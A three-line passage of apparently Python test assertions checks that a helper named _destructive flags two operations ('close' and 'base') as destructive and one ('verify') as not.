    assert _destructive(close)
    assert _destructive(base)
    assert not _destructive(verify)
